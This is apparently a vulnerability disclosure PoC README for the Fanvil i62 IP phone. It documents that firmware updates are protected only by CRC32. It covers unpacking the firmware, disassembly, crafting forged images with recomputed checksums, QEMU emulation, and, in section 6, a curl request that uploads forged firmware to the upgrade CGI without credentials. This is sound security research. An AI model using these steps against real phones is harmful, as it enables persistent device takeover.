# B16-15 PoC — Fanvil i62, firmware V0.2.2-2.12.56-2524-D0.29.0: unsigned firmware update (integrity = CRC32 only)

Everything below was run on the analysis server against unpacked firmware files and QEMU; no real device was contacted.
Paths are relative to a scratch work directory (`_work/`, deleted at the end); `<poc>` is this directory.

## 1. Unpack (read-only on the firmware)

```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH     # unsquashfs, mksquashfs, clang, lld, cpio
FW=~/FirmwareUpdateAudit/downloads/batch_16/fanvil/I62-fanvil-3941-full-V0.2.2-2.12.56-2524-D0.29.0-T2026-11-03-09.23.11.z
mkdir -p _work && cd _work
for off in 2296860 9976860 17423388; do unsquashfs -no-progress -offset $off -d fs$off "$FW"; done   # /, /customer, /config
```

## 2. Static evidence (`evidence/static/`)

```sh
llvm-objdump -d --triple=thumbv7-linux-gnueabihf --no-show-raw-insn fs2296860/lib/libota.so > libota.dis
python3 -I <poc>/tools/annot.py fs2296860/lib/libota.so libota.dis > libota.annot
python3 -I <poc>/tools/showfn.py libota.annot ota_ProgramBin          # 0x5828: header CRC32, ota_ProgramImage, payload CRC32 after the write
python3 -I <poc>/tools/showfn.py libota.annot ota_isValidTypeHdr      # 0x4ccc: magic 0x7d9f8001 + CRC32
python3 -I <poc>/tools/showfn.py libota.annot ota_file_upgrade_from_fp
llvm-objdump -d --triple=thumbv7-linux-gnueabihf --no-show-raw-insn --start-address=0x10b88 --stop-address=0x11d18 \
    fs2296860/webroot/cgi-bin/ota-upgrade-cgi > cgi.dis                # stripped, non-PIE: force Thumb on the text section
python3 -I <poc>/tools/cgiannot.py fs2296860/webroot/cgi-bin/ota-upgrade-cgi cgi.dis > cgi.annot   # resolves rodata strings
python3 -I <poc>/craft.py info "$FW"                                   # every stored CRC32 vs. the bytes
```

## 3. Craft the images

```sh
bash <poc>/mk_poc_rootfs.sh .        # vendor rootfs + one echo line at the top of /etc/init.d/rcS -> rootfs_poc.sqfs
python3 -I <poc>/craft.py make "$FW" img rootfs_poc.sqfs
# img/t1_vendor.z                 untouched vendor image
# img/t2_tampered_stale_crc.z     attacker rootfs, CRC32 fields left as shipped   -> rejected (after being written)
# img/t3_tampered_restamped.z     same bytes, CRC32 fields recomputed              -> accepted, programmed
```
Recorded output: `evidence/craft.txt`, `evidence/mk_poc_rootfs.txt`.

## 4. Level 2 — the firmware's own `libota.so` under qemu-arm

```sh
sh <poc>/build_ota_check.sh fs2296860 ota_check           # freestanding harness: vendor CRC32 functions, control flow mirrored
sh <poc>/run_l2.sh fs2296860 ota_check img evidence/l2_qemu_user
sh <poc>/build_ota_full.sh fs2296860 ota_full             # hosted harness (vendor uClibc crt sequence)
bash <poc>/run_l2_full.sh fs2296860 ota_full img . evidence/l2_full_chain t1_vendor t2_tampered_stale_crc t3_tampered_restamped
```
`ota_full` calls the unmodified `ota_file_upgrade_from_fp()`. The NAND is replaced by files (`mkfake.py`) bound onto
`/dev/mtdN` with bwrap; `ioctl` (MEMGETINFO), `oSystem` (`flash_eraseall`) and `pwrite` are shimmed in `ota_full.c`
(logged, `pwrite` performed). `mkfake.py verify` then compares every image entry with the partition contents.
Recorded output: `evidence/l2_qemu_user/transcript.txt`, `evidence/l2_full_chain/transcript_full.txt`.

## 5. Level 1 — full-system QEMU (vendor userland)

```sh
bash <poc>/emu/run_l1.sh <poc> ~/datasets/kernels/arm_virt evidence
#   = stage.sh (initramfs: three filesystems + virtio modules + lab /init; maintenance mode forces the demo.sh key event)
#   + vm_poc.py --guest-cmd      (uploads to /cgi-bin/ota-upgrade-cgi without credentials, records responses + console + guest state)
#   + stage.sh normal with ROOTFS=pocfs, vm_poc.py --boot-only   (boots the attacker-built firmware, waits for the rcS marker)
```
QEMU: `-machine virt,highmem=off -cpu cortex-a15 -m 512`, Debian `vmlinuz-6.1.0-50-armmp`, `restrict=on` slirp with a
loopback `hostfwd` to guest `192.168.1.179:8080`, one VM at a time, terminated in a `finally` block.
Recorded output: `evidence/l1_driver_stdout.txt`, `evidence/l1_fullsystem/`, `evidence/l1_forged_boot/`.

Lab deviations from a real i62: generic 6.1 kernel instead of the vendor 4.9.84 (vendor modules do not load); no NAND, so the
live CGI chain stops at `cannot read partition table`; RAM initramfs with `/`, `/customer`, `/config` pre-mounted; the
`getFirstEvent` line of `demo.sh` is replaced by a fixed value only in the maintenance-mode run. No vendor binary is modified.

## 6. Exploit request (what the upgrade page sends)

```sh
# device in maintenance mode (BusyBox httpd on :8080), no cookie / credentials:
curl -H 'Expect:' -F 'filename=@img/t3_tampered_restamped.z;type=application/octet-stream' \
     'http://<device>:8080/cgi-bin/ota-upgrade-cgi?page=upgrade_and_reboot&action=submit'
```

## 7. Screenshots

```sh
python3 -I <poc>/tools/mkshots.py <poc> <report_dir>      # renders image/1..5 from the evidence files with tools/shot/shot.py
```

## Evidence index

| Path | Content |
|---|---|
| `evidence/l2_full_chain/transcript_full.txt` | vendor `ota_file_upgrade_from_fp()` on t1/t2/t3: open/ioctl/oSystem/pwrite trace, flash comparison |
| `evidence/l2_qemu_user/transcript.txt` | vendor CRC32 functions of libota.so on t1/t2/t3 |
| `evidence/l1_driver_stdout.txt`, `evidence/l1_fullsystem/` | full-system run: argv, summary.json, HTTP responses, console per upload, guest state |
| `evidence/l1_forged_boot/` | boot of the attacker-built rootfs: marker line on the serial console |
| `evidence/craft.txt`, `evidence/static/hashes_and_header.txt` | CRC32 tables, image header dump, hashes of quoted firmware files |
| `evidence/static/*.txt` | annotated libota / CGI listings, symbol tables, boot scripts, upgrade form |
| `evidence/shots/*.txt` | sources of the screenshots |
